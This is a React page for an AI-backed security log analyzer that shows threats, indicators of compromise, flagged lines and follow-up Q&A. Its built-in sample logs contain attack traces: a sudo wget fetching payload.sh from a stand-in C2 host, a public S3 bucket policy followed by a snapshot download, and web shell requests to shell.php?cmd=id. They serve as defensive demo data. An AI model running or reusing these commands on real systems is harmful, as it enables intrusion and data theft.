"use client";

import { useState, useRef, useCallback, useMemo } from "react";

type Severity = "low" | "medium" | "high" | "critical";

type Threat = {
  name: string;
  severity: Severity;
  evidence: string;
  plain_explanation: string;
};
type IOCs = {
  ips: string[];
  users: string[];
  domains: string[];
  hashes: string[];
  ports: string[];
  event_ids: string[];
};
type FlaggedLine = {
  line_number: number;
  severity: Severity;
  reason: string;
};
type Analysis = {
  summary: string;
  threats: Threat[];
  iocs: IOCs;
  flagged_lines: FlaggedLine[];
  recommended_actions: string[];
  confidence: number;
  provider: string;
};
type QAItem = { question: string; answer: string; provider: string };
type FilterMode = "all" | "critical" | "high" | "medium_plus";

const SEVERITY_BADGE: Record<Severity, string> = {
  low: "bg-green-900/40 text-green-300 border-green-700",
  medium: "bg-yellow-900/40 text-yellow-300 border-yellow-700",
  high: "bg-orange-900/40 text-orange-300 border-orange-700",
  critical: "bg-red-900/40 text-red-300 border-red-700",
};

const LINE_BG: Record<Severity, string> = {
  low: "bg-green-900/20 border-l-4 border-green-600",
  medium: "bg-yellow-900/20 border-l-4 border-yellow-600",
  high: "bg-orange-900/25 border-l-4 border-orange-600",
  critical: "bg-red-900/30 border-l-4 border-red-600",
};

const VERDICT_STYLES: Record<Severity | "none", { bg: string; emoji: string; label: string; text: string }> = {
  none: {
    bg: "bg-slate-800 border-slate-700",
    emoji: "🟢",
    label: "CLEAN",
    text: "text-green-300",
  },
  low: {
    bg: "bg-green-900/30 border-green-700",
    emoji: "🟢",
    label: "LOW",
    text: "text-green-300",
  },
  medium: {
    bg: "bg-yellow-900/30 border-yellow-700",
    emoji: "🟡",
    label: "MEDIUM",
    text: "text-yellow-300",
  },
  high: {
    bg: "bg-orange-900/30 border-orange-700",
    emoji: "🟠",
    label: "HIGH",
    text: "text-orange-300",
  },
  critical: {
    bg: "bg-red-900/40 border-red-700",
    emoji: "🔴",
    label: "CRITICAL",
    text: "text-red-300",
  },
};

const SEVERITY_RANK: Record<Severity, number> = { low: 1, medium: 2, high: 3, critical: 4 };

const SAMPLES: Record<string, { label: string; content: string }> = {
  ssh: {
    label: "SSH brute-force",
    content: `Apr 25 03:14:22 web01 sshd[12451]: Failed password for root from 185.234.219.12 port 51883 ssh2
Apr 25 03:14:24 web01 sshd[12451]: Failed password for root from 185.234.219.12 port 51883 ssh2
Apr 25 03:14:27 web01 sshd[12451]: Failed password for admin from 185.234.219.12 port 51883 ssh2
Apr 25 03:14:31 web01 sshd[12451]: Accepted password for admin from 185.234.219.12 port 51890 ssh2
Apr 25 03:14:35 web01 sudo: admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/usr/bin/wget http://malware-c2.example.net/payload.sh`,
  },
  cloudtrail: {
    label: "AWS CloudTrail",
    content: `{"eventTime":"2026-04-25T02:14:11Z","eventName":"ConsoleLogin","sourceIPAddress":"45.61.165.92","userIdentity":{"userName":"deploy-bot","type":"IAMUser"},"responseElements":{"ConsoleLogin":"Success"},"additionalEventData":{"MFAUsed":"No"}}
{"eventTime":"2026-04-25T02:14:48Z","eventName":"CreateAccessKey","sourceIPAddress":"45.61.165.92","userIdentity":{"userName":"deploy-bot"},"requestParameters":{"userName":"deploy-bot"}}
{"eventTime":"2026-04-25T02:15:30Z","eventName":"PutBucketPolicy","sourceIPAddress":"45.61.165.92","userIdentity":{"userName":"deploy-bot"},"requestParameters":{"bucketName":"company-backups","policy":"{\\"Statement\\":[{\\"Effect\\":\\"Allow\\",\\"Principal\\":\\"*\\",\\"Action\\":\\"s3:GetObject\\"}]}"}}
{"eventTime":"2026-04-25T02:16:02Z","eventName":"GetObject","sourceIPAddress":"45.61.165.92","userIdentity":{"userName":"deploy-bot"},"requestParameters":{"bucketName":"company-backups","key":"db-prod-snapshot.tar.gz"}}`,
  },
  nginx: {
    label: "nginx scan",
    content: `185.220.101.42 - - [25/Apr/2026:04:22:11 +0000] "GET /.env HTTP/1.1" 404 162 "-" "Mozilla/5.0"
185.220.101.42 - - [25/Apr/2026:04:22:12 +0000] "GET /.git/config HTTP/1.1" 404 162 "-" "Mozilla/5.0"
185.220.101.42 - - [25/Apr/2026:04:22:13 +0000] "GET /wp-admin/setup-config.php HTTP/1.1" 404 162 "-" "Mozilla/5.0"
185.220.101.42 - - [25/Apr/2026:04:22:14 +0000] "GET /admin/config.php HTTP/1.1" 404 162 "-" "Mozilla/5.0"
185.220.101.42 - - [25/Apr/2026:04:22:18 +0000] "POST /api/upload HTTP/1.1" 200 412 "-" "curl/7.81.0"
185.220.101.42 - - [25/Apr/2026:04:22:19 +0000] "GET /uploads/shell.php?cmd=id HTTP/1.1" 200 38 "-" "curl/7.81.0"`,
  },
};

export default function Page() {
  const [logs, setLogs] = useState("");
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [result, setResult] = useState<Analysis | null>(null);
  const [dragOver, setDragOver] = useState(false);

  const [question, setQuestion] = useState("");
  const [qaLoading, setQaLoading] = useState(false);
  const [qaError, setQaError] = useState<string | null>(null);
  const [qaHistory, setQaHistory] = useState<QAItem[]>([]);

  const [filter, setFilter] = useState<FilterMode>("all");

  const fileInputRef = useRef<HTMLInputElement>(null);

  async function readFile(file: File) {
    if (file.size > 2 * 1024 * 1024) {
      setError("File is larger than 2MB. Please trim it down.");
      return;
    }
    const text = await file.text();
    setLogs(text);
    setError(null);
  }

  function onPickFile(e: React.ChangeEvent<HTMLInputElement>) {
    const f = e.target.files?.[0];
    if (f) readFile(f);
    e.target.value = "";
  }

  const onDrop = useCallback((e: React.DragEvent) => {
    e.preventDefault();
    setDragOver(false);
    const f = e.dataTransfer.files?.[0];
    if (f) readFile(f);
  }, []);

  function loadSample(key: string) {
    setLogs(SAMPLES[key].content);
    setResult(null);
    setError(null);
    setQaHistory([]);
    setFilter("all");
  }

  async function analyze() {
    setError(null);
    setResult(null);
    setQaHistory([]);
    setFilter("all");
    if (!logs.trim()) {
      setError("Paste log content, drop a file, or pick a sample first.");
      return;
    }
    setLoading(true);
    try {
      const res = await fetch("/api/analyze", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ mode: "analyze", logs }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.error || "Analysis failed");
      setResult(data as Analysis);
    } catch (e: any) {
      setError(e.message || "Something went wrong");
    } finally {
      setLoading(false);
    }
  }

  async function askFollowUp() {
    if (!question.trim() || !result) return;
    setQaError(null);
    setQaLoading(true);
    const q = question;
    setQuestion("");
    try {
      const res = await fetch("/api/analyze", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ mode: "qa", logs, analysis: result, question: q }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.error || "Question failed");
      setQaHistory((h) => [...h, { question: q, answer: data.answer, provider: data.provider }]);
    } catch (e: any) {
      setQaError(e.message || "Something went wrong");
      setQuestion(q);
    } finally {
      setQaLoading(false);
    }
  }

  function copyJson() {
    if (!result) return;
    navigator.clipboard.writeText(JSON.stringify(result, null, 2));
  }

  function downloadMarkdown() {
    if (!result) return;
    const md = renderMarkdown(result, qaHistory);
    const blob = new Blob([md], { type: "text/markdown" });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = `log-analysis-${new Date().toISOString().slice(0, 10)}.md`;
    a.click();
    URL.revokeObjectURL(url);
  }

  return (
    <main className="max-w-6xl mx-auto px-6 py-10">
      <header className="mb-8">
        <h1 className="text-3xl font-semibold">Log Analyzer</h1>
        <p className="text-slate-400 mt-1">
          Paste, drop, or pick a sample. AI returns summary, threats, IOCs, highlighted lines, and recommended actions.
        </p>
      </header>

      <section className="space-y-3">
        <div className="flex items-center gap-2 flex-wrap">
          <span className="text-sm text-slate-400 mr-1">Try a sample:</span>
          {Object.entries(SAMPLES).map(([k, s]) => (
            <button
              key={k}
              onClick={() => loadSample(k)}
              className="text-xs px-2.5 py-1 rounded border border-slate-700 bg-slate-800/60 hover:bg-slate-800"
            >
              {s.label}
            </button>
          ))}
          <button
            onClick={() => fileInputRef.current?.click()}
            className="text-xs px-2.5 py-1 rounded border border-slate-700 bg-slate-800/60 hover:bg-slate-800 ml-auto"
          >
            Upload file
          </button>
          <input
            ref={fileInputRef}
            type="file"
            accept=".log,.txt,.json,.csv,.out,text/*,application/json"
            onChange={onPickFile}
            className="hidden"
          />
        </div>

        <div
          onDragOver={(e) => {
            e.preventDefault();
            setDragOver(true);
          }}
          onDragLeave={() => setDragOver(false)}
          onDrop={onDrop}
          className={`relative rounded-lg border ${
            dragOver ? "border-indigo-500 bg-slate-900/80" : "border-slate-700 bg-slate-900"
          }`}
        >
          <textarea
            value={logs}
            onChange={(e) => setLogs(e.target.value)}
            placeholder="Paste logs here, or drop a .log / .txt / .json file anywhere on this box..."
            className="w-full h-64 p-4 bg-transparent font-mono text-sm focus:outline-none resize-y"
          />
          {dragOver && (
            <div className="absolute inset-0 flex items-center justify-center pointer-events-none text-indigo-300 font-medium">
              Drop file to load
            </div>
          )}
        </div>

        <div className="flex items-center gap-3">
          <button
            onClick={analyze}
            disabled={loading}
            className="px-5 py-2.5 rounded-lg bg-indigo-600 hover:bg-indigo-500 disabled:bg-slate-700 disabled:cursor-not-allowed font-medium"
          >
            {loading ? "Analyzing..." : "Analyze with AI"}
          </button>
          {logs && (
            <button
              onClick={() => {
                setLogs("");
                setResult(null);
                setError(null);
                setQaHistory([]);
                setFilter("all");
              }}
              className="text-sm text-slate-400 hover:text-slate-200"
            >
              Clear
            </button>
          )}
          {error && <span className="text-red-400 text-sm">{error}</span>}
        </div>
      </section>

      {result && (
        <Results
          result={result}
          logs={logs}
          qaHistory={qaHistory}
          question={question}
          setQuestion={setQuestion}
          askFollowUp={askFollowUp}
          qaLoading={qaLoading}
          qaError={qaError}
          copyJson={copyJson}
          downloadMarkdown={downloadMarkdown}
          filter={filter}
          setFilter={setFilter}
        />
      )}
    </main>
  );
}

function passesFilter(sev: Severity, mode: FilterMode) {
  if (mode === "all") return true;
  if (mode === "critical") return sev === "critical";
  if (mode === "high") return sev === "high" || sev === "critical";
  if (mode === "medium_plus") return SEVERITY_RANK[sev] >= 2;
  return true;
}

function Results(props: {
  result: Analysis;
  logs: string;
  qaHistory: QAItem[];
  question: string;
  setQuestion: (s: string) => void;
  askFollowUp: () => void;
  qaLoading: boolean;
  qaError: string | null;
  copyJson: () => void;
  downloadMarkdown: () => void;
  filter: FilterMode;
  setFilter: (m: FilterMode) => void;
}) {
  const {
    result,
    logs,
    qaHistory,
    question,
    setQuestion,
    askFollowUp,
    qaLoading,
    qaError,
    copyJson,
    downloadMarkdown,
    filter,
    setFilter,
  } = props;

  const counts = useMemo(() => {
    const c: Record<Severity, number> = { low: 0, medium: 0, high: 0, critical: 0 };
    result.threats.forEach((t) => {
      c[t.severity] = (c[t.severity] || 0) + 1;
    });
    return c;
  }, [result.threats]);

  const overall: Severity | "none" = useMemo(() => {
    if (result.threats.length === 0) return "none";
    let worst: Severity = "low";
    result.threats.forEach((t) => {
      if (SEVERITY_RANK[t.severity] > SEVERITY_RANK[worst]) worst = t.severity;
    });
    return worst;
  }, [result.threats]);

  const visibleThreats = useMemo(
    () => result.threats.filter((t) => passesFilter(t.severity, filter)),
    [result.threats, filter]
  );
  const visibleFlagged = useMemo(
    () => result.flagged_lines.filter((f) => passesFilter(f.severity, filter)),
    [result.flagged_lines, filter]
  );

  return (
    <section className="mt-10 space-y-6">
      <div className="p-5 rounded-lg bg-slate-900/60 border border-slate-800">
        <div className="flex items-center justify-between mb-2 gap-3 flex-wrap">
          <h2 className="text-lg font-semibold">Summary</h2>
          <div className="flex items-center gap-3">
            <span className="text-xs text-slate-400">
              via {result.provider} - confidence {Math.round(result.confidence * 100)}%
            </span>
            <button onClick={copyJson} className="text-xs px-2 py-1 rounded border border-slate-700 hover:bg-slate-800">
              Copy JSON
            </button>
            <button onClick={downloadMarkdown} className="text-xs px-2 py-1 rounded border border-slate-700 hover:bg-slate-800">
              Download .md
            </button>
          </div>
        </div>
        <p className="text-slate-200 leading-relaxed">{result.summary}</p>
      </div>

      <VerdictBanner overall={overall} counts={counts} totalThreats={result.threats.length} />

      <FilterBar filter={filter} setFilter={setFilter} counts={counts} />

      <IOCsPanel iocs={result.iocs} />

      <div className="p-5 rounded-lg bg-slate-900/60 border border-slate-800">
        <div className="flex items-center justify-between mb-3 flex-wrap gap-2">
          <h2 className="text-lg font-semibold">Detected threats</h2>
          {filter !== "all" && (
            <span className="text-xs text-slate-400">
              showing {visibleThreats.length} of {result.threats.length}
            </span>
          )}
        </div>
        {result.threats.length === 0 ? (
          <p className="text-slate-400 text-sm">No threats detected.</p>
        ) : visibleThreats.length === 0 ? (
          <p className="text-slate-400 text-sm">No threats match the current filter.</p>
        ) : (
          <ul className="space-y-3">
            {visibleThreats.map((t, i) => (
              <li key={i} className="border border-slate-800 rounded-md p-3">
                <div className="flex items-center gap-2 mb-1 flex-wrap">
                  <span className={`text-xs px-2 py-0.5 rounded border ${SEVERITY_BADGE[t.severity]}`}>
                    {t.severity.toUpperCase()}
                  </span>
                  <span className="font-medium">{t.name}</span>
                </div>
                {t.plain_explanation && (
                  <p className="text-sm text-slate-300 italic mb-1">{t.plain_explanation}</p>
                )}
                <p className="text-sm text-slate-400">
                  <span className="text-slate-500">Evidence:</span> {t.evidence}
                </p>
              </li>
            ))}
          </ul>
        )}
      </div>

      <AnnotatedLog logs={logs} flagged={visibleFlagged} totalLines={result.flagged_lines.length} filter={filter} />

      <div className="p-5 rounded-lg bg-slate-900/60 border border-slate-800">
        <h2 className="text-lg font-semibold mb-3">Recommended actions</h2>
        {result.recommended_actions.length === 0 ? (
          <p className="text-slate-400 text-sm">No actions recommended.</p>
        ) : (
          <ol className="list-decimal list-inside space-y-1.5 text-slate-200 text-sm">
            {result.recommended_actions.map((a, i) => (
              <li key={i}>{a}</li>
            ))}
          </ol>
        )}
      </div>

      <div className="p-5 rounded-lg bg-slate-900/60 border border-slate-800">
        <h2 className="text-lg font-semibold mb-3">Ask follow-up questions</h2>
        <div className="space-y-3">
          {qaHistory.map((qa, i) => (
            <div key={i} className="space-y-1.5">
              <div className="text-sm text-indigo-300">Q: {qa.question}</div>
              <div className="text-sm text-slate-200 whitespace-pre-wrap pl-4 border-l-2 border-slate-700">
                {qa.answer}
              </div>
              <div className="text-xs text-slate-500 pl-4">via {qa.provider}</div>
            </div>
          ))}
        </div>
        <div className="mt-3 flex gap-2">
          <input
            value={question}
            onChange={(e) => setQuestion(e.target.value)}
            onKeyDown={(e) => {
              if (e.key === "Enter" && !qaLoading) askFollowUp();
            }}
            placeholder="e.g. Which IP is most suspicious and why?"
            className="flex-1 px-3 py-2 rounded bg-slate-900 border border-slate-700 text-sm focus:outline-none focus:ring-2 focus:ring-indigo-500"
          />
          <button
            onClick={askFollowUp}
            disabled={qaLoading || !question.trim()}
            className="px-4 py-2 rounded bg-indigo-600 hover:bg-indigo-500 disabled:bg-slate-700 disabled:cursor-not-allowed text-sm font-medium"
          >
            {qaLoading ? "..." : "Ask"}
          </button>
        </div>
        {qaError && <div className="text-red-400 text-sm mt-2">{qaError}</div>}
      </div>
    </section>
  );
}

function VerdictBanner({
  overall,
  counts,
  totalThreats,
}: {
  overall: Severity | "none";
  counts: Record<Severity, number>;
  totalThreats: number;
}) {
  const v = VERDICT_STYLES[overall];
  const message =
    overall === "none"
      ? "No threats detected"
      : overall === "critical"
      ? "Immediate attention required"
      : overall === "high"
      ? "Investigate as soon as possible"
      : overall === "medium"
      ? "Worth a closer look"
      : "Low-priority findings";

  return (
    <div className={`p-5 rounded-lg border-2 ${v.bg}`}>
      <div className="flex items-center justify-between gap-3 flex-wrap">
        <div className="flex items-center gap-3">
          <span className="text-2xl">{v.emoji}</span>
          <div>
            <div className={`text-lg font-bold ${v.text}`}>{v.label}</div>
            <div className="text-sm text-slate-300">{message}</div>
          </div>
        </div>
        {totalThreats > 0 && (
          <div className="flex items-center gap-2 flex-wrap">
            <Counter label="critical" value={counts.critical} sev="critical" />
            <Counter label="high" value={counts.high} sev="high" />
            <Counter label="medium" value={counts.medium} sev="medium" />
            <Counter label="low" value={counts.low} sev="low" />
          </div>
        )}
      </div>
    </div>
  );
}

function Counter({ label, value, sev }: { label: string; value: number; sev: Severity }) {
  const dim = value === 0 ? "opacity-40" : "";
  return (
    <span className={`text-xs px-2 py-1 rounded border ${SEVERITY_BADGE[sev]} ${dim}`}>
      {value} {label}
    </span>
  );
}

function FilterBar({
  filter,
  setFilter,
  counts,
}: {
  filter: FilterMode;
  setFilter: (m: FilterMode) => void;
  counts: Record<Severity, number>;
}) {
  const total = counts.low + counts.medium + counts.high + counts.critical;
  if (total === 0) return null;

  const Btn = ({ mode, label }: { mode: FilterMode; label: string }) => (
    <button
      onClick={() => setFilter(mode)}
      className={`text-xs px-3 py-1.5 rounded border ${
        filter === mode
          ? "bg-indigo-600 border-indigo-500 text-white"
          : "bg-slate-800/60 border-slate-700 text-slate-300 hover:bg-slate-800"
      }`}
    >
      {label}
    </button>
  );

  return (
    <div className="flex items-center gap-2 flex-wrap text-sm">
      <span className="text-slate-400 mr-1">Filter:</span>
      <Btn mode="all" label={`All (${total})`} />
      <Btn mode="critical" label={`Critical (${counts.critical})`} />
      <Btn mode="high" label={`High+ (${counts.high + counts.critical})`} />
      <Btn mode="medium_plus" label={`Medium+ (${counts.medium + counts.high + counts.critical})`} />
    </div>
  );
}

function IOCsPanel({ iocs }: { iocs: IOCs }) {
  const groups: Array<{ label: string; items: string[] }> = [
    { label: "IPs", items: iocs.ips },
    { label: "Ports", items: iocs.ports },
    { label: "Event IDs", items: iocs.event_ids },
    { label: "Users", items: iocs.users },
    { label: "Domains", items: iocs.domains },
    { label: "Hashes", items: iocs.hashes },
  ];
  const total = groups.reduce((n, g) => n + g.items.length, 0);
  return (
    <div className="p-5 rounded-lg bg-slate-900/60 border border-slate-800">
      <div className="flex items-center justify-between mb-3">
        <h2 className="text-lg font-semibold">Indicators of compromise</h2>
        <span className="text-xs text-slate-400">{total} total</span>
      </div>
      {total === 0 ? (
        <p className="text-slate-400 text-sm">No indicators extracted.</p>
      ) : (
        <div className="grid sm:grid-cols-2 lg:grid-cols-3 gap-4">
          {groups.map(
            (g) =>
              g.items.length > 0 && (
                <div key={g.label}>
                  <div className="text-xs uppercase tracking-wider text-slate-400 mb-1.5">{g.label}</div>
                  <div className="flex flex-wrap gap-1.5">
                    {g.items.map((x, i) => (
                      <code
                        key={i}
                        className="text-xs px-2 py-0.5 rounded bg-slate-800 border border-slate-700 text-slate-200"
                      >
                        {x}
                      </code>
                    ))}
                  </div>
                </div>
              )
          )}
        </div>
      )}
    </div>
  );
}

function AnnotatedLog({
  logs,
  flagged,
  totalLines,
  filter,
}: {
  logs: string;
  flagged: FlaggedLine[];
  totalLines: number;
  filter: FilterMode;
}) {
  const lines = useMemo(() => logs.split(/\r?\n/), [logs]);
  const flaggedMap = useMemo(() => {
    const m = new Map<number, FlaggedLine>();
    flagged.forEach((f) => m.set(f.line_number, f));
    return m;
  }, [flagged]);

  return (
    <div className="p-5 rounded-lg bg-slate-900/60 border border-slate-800">
      <div className="flex items-center justify-between mb-3 flex-wrap gap-2">
        <h2 className="text-lg font-semibold">Annotated log</h2>
        <span className="text-xs text-slate-400">
          {filter === "all"
            ? `${flagged.length} of ${lines.length} lines flagged`
            : `${flagged.length} of ${totalLines} flagged lines shown (filter active)`}
        </span>
      </div>
      <div className="rounded-md bg-slate-950 border border-slate-800 overflow-hidden">
        <pre className="text-xs font-mono overflow-x-auto">
          {lines.map((line, i) => {
            const lineNum = i + 1;
            const f = flaggedMap.get(lineNum);
            const bg = f ? LINE_BG[f.severity] : "";
            return (
              <div key={i} className={`flex ${bg}`}>
                <span className="select-none text-slate-600 px-3 py-0.5 border-r border-slate-800 text-right min-w-[3rem]">
                  {lineNum}
                </span>
                <span className="px-3 py-0.5 whitespace-pre-wrap break-all flex-1">
                  {line || "\u00A0"}
                </span>
                {f && (
                  <span
                    className={`text-[10px] px-2 py-0.5 self-center mr-2 rounded border ${SEVERITY_BADGE[f.severity]}`}
                    title={f.reason}
                  >
                    {f.severity.toUpperCase()}
                  </span>
                )}
              </div>
            );
          })}
        </pre>
      </div>
      {flagged.length > 0 && (
        <ul className="mt-3 space-y-1 text-xs text-slate-300">
          {flagged.map((f, i) => (
            <li key={i} className="flex gap-2">
              <span className={`px-1.5 py-0.5 rounded border text-[10px] ${SEVERITY_BADGE[f.severity]}`}>
                line {f.line_number}
              </span>
              <span className="text-slate-400">{f.reason}</span>
            </li>
          ))}
        </ul>
      )}
    </div>
  );
}

function renderMarkdown(r: Analysis, qa: QAItem[]) {
  const lines: string[] = [];
  lines.push(`# Log Analysis`, ``);
  lines.push(`_Generated by ${r.provider} - confidence ${Math.round(r.confidence * 100)}%_`, ``);
  lines.push(`## Summary`, ``, r.summary, ``);
  lines.push(`## Indicators of compromise`, ``);
  lines.push(`- IPs: ${r.iocs.ips.join(", ") || "none"}`);
  lines.push(`- Ports: ${r.iocs.ports.join(", ") || "none"}`);
  lines.push(`- Event IDs: ${r.iocs.event_ids.join(", ") || "none"}`);
  lines.push(`- Users: ${r.iocs.users.join(", ") || "none"}`);
  lines.push(`- Domains: ${r.iocs.domains.join(", ") || "none"}`);
  lines.push(`- Hashes: ${r.iocs.hashes.join(", ") || "none"}`);
  lines.push(``, `## Threats`, ``);
  if (r.threats.length === 0) lines.push(`_None detected._`, ``);
  else
    r.threats.forEach((t) => {
      lines.push(`- **[${t.severity.toUpperCase()}] ${t.name}**`);
      if (t.plain_explanation) lines.push(`  - ${t.plain_explanation}`);
      lines.push(`  - Evidence: ${t.evidence}`);
    });
  lines.push(``, `## Flagged lines`, ``);
  if (r.flagged_lines.length === 0) lines.push(`_None._`);
  else r.flagged_lines.forEach((f) => lines.push(`- Line ${f.line_number} [${f.severity.toUpperCase()}]: ${f.reason}`));
  lines.push(``, `## Recommended actions`, ``);
  if (r.recommended_actions.length === 0) lines.push(`_None._`);
  else r.recommended_actions.forEach((a, i) => lines.push(`${i + 1}. ${a}`));
  if (qa.length > 0) {
    lines.push(``, `## Follow-up Q and A`, ``);
    qa.forEach((x) => lines.push(`**Q:** ${x.question}`, ``, x.answer, ``));
  }
  return lines.join("\n");
}
